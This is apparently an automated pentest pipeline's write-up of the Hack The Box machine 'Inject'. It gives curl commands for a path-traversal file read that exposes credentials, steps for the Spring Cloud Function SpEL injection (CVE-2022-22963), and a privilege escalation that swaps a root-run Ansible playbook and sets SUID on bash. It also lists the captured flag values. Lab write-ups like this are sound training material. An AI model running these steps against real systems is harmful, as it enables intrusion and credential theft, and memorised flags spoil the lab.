# Inject (HTB machine 533)

- **Difficulty** 40 (Easy), Linux
- **Started** 2026-11-27T03:24:33Z, IP `10.129.228.213`
- **ArTeX task** 94
- **User flag** `0a239194f0792acbeb4eba72063eee83` — accepted
- **Root flag** `7ccd8c1675df0f45722fa5b4494f137b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 86 blobs referencing `10.129.228.213`.
- ArTeX task `94`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Arbitrary file read via path traversal (show_image img) (finding #184, `path_traversal`)
  - **critical** — CVE-2022-22963 Spring Cloud Function SpEL RCE (finding #185, `code_injection`)
  - **high** — Root via staff-writable Ansible playbook dir run by root cron (finding #186, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.213, TCP 8080, Spring Boot "Zodd Cloud" (/var/www/WebApp), application properties show the app is expected to live under /var/www/WebApp. (finding #184)
- Endpoint: GET /show_image, parameter img (the same handler that serves legitimately uploaded images, e.g. ?img=test.png). (finding #184)
- Impacted data: any file readable by the web app's OS user (world-readable files like /etc/passwd, plus that user's readable home files and app config). (finding #184)
- Not exploitable through /upload filename traversal (filename appeared sanitised) or other query parameters (get, page, file did not read files) — the defect is specific to /show_image?img=. (finding #184)
- Asset: 10.129.228.213 port 8080/tcp (Spring Boot "Zodd Cloud" webapp). (finding #185)
- Interface: POST /functionRouter, header spring.cloud.function.routing-expression, body Content-Type: text/plain (any body accepted). (finding #185)
- Component: Spring Cloud Function, susceptible to CVE-2022-22963 (3.1.0–3.2.2 range). The exact build string was not read from the target; the class of vulnerability is confirmed by successful exploitation. (finding #185)
- Process identity: frank (uid 1000), group frank only — non-root, but a full user-level foothold. (finding #185)
- Asset: 10.129.228.213 (HTB "Inject", Linux; hostname not resolvable in this environment, /etc/hosts used). Ports 22/sshd and 8080/Spring Boot ("Zodd Cloud"). (finding #186)
- Vulnerable object: /opt/automation/tasks — drwxrwxr-x 2 root staff (0775, group-writable) containing the playbook executed by root. (finding #186)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #184 (high, `path_traversal`) — Arbitrary file read via path traversal (show_image img)**
- **Attack path:** The Spring Boot application "Zodd Cloud" on http://10.129.228.213:8080 concatenates the img query parameter of GET /show_image directly onto a fixed base directory (/var/www/WebApp/src/main/uploads/) with no normalisation or containment check. Any unauthenticated client can therefore supply ../ sequences and make the server return the bytes of any file the application's OS user can read. This was executed live and used to reach the foothold credential for the machine.
- **Reproduction / commands:** (1) Confirm the endpoint serves normal uploads (baseline): curl -s --noproxy '*' -i "http://10.129.228.213:8080/show_image?img=test.png" → HTTP/1.1 200, body is the uploaded PNG. (2) Supply a traversal payload with 6 ../ (the base directory /var/www/WebApp/src/main/uploads/ is five levels deep from /, plus the src/main/uploads segment chain): curl -s --noproxy '*' -i "http://10.129.228.213:8080/show_image?img=../../../../../../etc/passwd" → … (3) Read a home-directory secret: <redacted> -s --noproxy '*' "http://10.129.228.213:8080/show_image?img=../../../../../../home/frank/.m2/settings.xml" → Maven settings.xml containing <username>phil</username><password><password omitted></password>. (4) (Optional) Learn the exact base path from the error page — a non-existent path leaks it: curl -s --noproxy '*' "http://10.129.228.213:8080/show_image?img=home/frank/user.txt" → {"status":500,...,"message":"URL [file:/var/www/WebApp/src/main/uploads/home/frank/user.txt] …

**Finding #185 (critical, `code_injection`) — CVE-2022-22963 Spring Cloud Function SpEL RCE**
- **Attack path:** The Spring Boot application "Zodd Cloud" on http://10.129.228.213:8080 exposes the Spring Cloud Function routing endpoint POST /functionRouter. User-controlled SpEL supplied in the spring.cloud.function.routing-expression header is evaluated by the routing function without sanitization — CVE-2022-22963. This yields unauthenticated arbitrary OS command execution as the service account frank (uid 1000).
- **Reproduction / commands:** (1) Confirm the endpoint exists: curl -s --noproxy '*' -i -X POST 'http://10.129.228.213:8080/functionRouter' -H 'Content-Type: text/plain' --data 'x' (returns HTTP 500 with the Spring error JSON). (2) Inject a SpEL expression that shells out and writes output to the writable uploads directory (the response body will not contain stdout): curl -s --noproxy '*' -o /dev/null -w 'http=%{http_code}\n' -X POST 'http://10.129.228.213:8080/functionRouter' \ Expected … (3) Read the captured output via the path-traversal endpoint (finding #184): curl -s --noproxy '*' 'http://10.129.228.213:8080/show_image?img=rce.txt' Expected: uid=1000(frank) gid=1000(frank) groups=1000(frank) + frank. (4) Optional escalation proof of arbitrary command choice: run a second command writing to /tmp and read it with img=../../../../../../tmp/<file> (the uploads directory is prefixed to the path, so six ../ are required).

**Finding #186 (high, `privilege_escalation`) — Root via staff-writable Ansible playbook dir run by root cron**
- **Attack path:** On HTB Inject (10.129.228.213) the directory /opt/automation/tasks is drwxrwxr-x root:staff and holds the Ansible playbook playbook_1.yml that a root-privileged scheduler (/usr/local/bin/ansible-parallel) executes. Local user phil (uid 1001, supplementary group staff) can create and replace files in that directory, so replacing playbook_1.yml with a phil-owned playbook executed arbitrary shell commands as root. This was used to read /root/root.txt and set SUID on /bin/bash.
- **Reproduction / commands:** (1) Confirm the weak permission and group membership: su - phil -c 'id; groups; ls -la /opt /opt/automation /opt/automation/tasks' → uid=1001(phil) ... groups=1001(phil),50(staff); drwxrwxr-x 2 root staff ... /opt/automation/tasks; inside, -rw-r--r-- 1 root root 150 ... … (2) Read the legitimate playbook to confirm it is root-run automation for the webapp service (cat /opt/automation/tasks/playbook_1.yml). (3) Create the malicious playbook locally and transfer it (base64 through the RCE, or scp/ssh as phil): see ## PoC for pwn.yml and the deploy one-liners. (4) As phil, place it over the root-owned playbook. The file itself is not writable by phil (0644 root:root) but the directory is group-writable, so a rename within the directory replaces it: cp /tmp/pwn.yml /opt/automation/tasks/playbook_pwn.yml cp /tmp/pwn.yml …

### Privilege escalation

- **Finding #184 (high) — Arbitrary file read via path traversal (show_image img):** The Spring Boot application "Zodd Cloud" on http://10.129.228.213:8080 concatenates the img query parameter of GET /show_image directly onto a fixed base directory (/var/www/WebApp/src/main/uploads/) with no normalisation or containment check. Any unauthenticated client can therefore supply ../ sequences and make the server return the bytes of any file the application's OS user can read. This was executed live and used to reach the foothold credential for the machine.
- **Finding #186 (high) — Root via staff-writable Ansible playbook dir run by root cron:** On HTB Inject (10.129.228.213) the directory /opt/automation/tasks is drwxrwxr-x root:staff and holds the Ansible playbook playbook_1.yml that a root-privileged scheduler (/usr/local/bin/ansible-parallel) executes. Local user phil (uid 1001, supplementary group staff) can create and replace files in that directory, so replacing playbook_1.yml with a phil-owned playbook executed arbitrary shell commands as root. This was used to read /root/root.txt and set SUID on /bin/bash.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 533).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=94` has status `done`, completed `2026-11-27T03:38:02.01004+00:00`.
- Findings recorded for this task: 3 (finding IDs #184, #185, #186).
- Measured impact recorded in finding reports: #184: Measured live against the target: 7 of 26 distinct file paths attempted returned real file contents; the other 19 returned either a 500 JSON error (... cannot be resolved in the file system ...) or a 200 with a 0-byte body. Read successfully: /etc/passwd (HTTP 200 … | #185: 4 of 4 injection payloads executed live (0 blocked): id; whoami, a su - phil command block, a phil recon/user-flag block, and a frank recon block. Every POST returned HTTP 500 (the expression throws after exec), yet all side effects landed. Command execution context confirmed …

### Source references

- Queue entry: `notes/queue.json` (id 533, slug `inject-533`, state `solved`, retired `true`).
- Task record: `data/tasks/94/` (13 files; task name `HTB Inject (10.129.228.213)`).
- Local ARTEX task DB findings: #184, #185, #186.
- Captured transcripts: `data/transcripts/conv-185.jsonl`, `data/transcripts/conv-186.jsonl`, `data/transcripts/conv-187.jsonl`, `data/transcripts/exp94-planner.jsonl`, `data/transcripts/exp94-worker-i1229.jsonl`, `data/transcripts/exp94-worker-i1236.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 86 blobs referencing `10.129.228.213`.
- Historical ARTEX run log: `.work/logs/box-533.log` (main checkout).
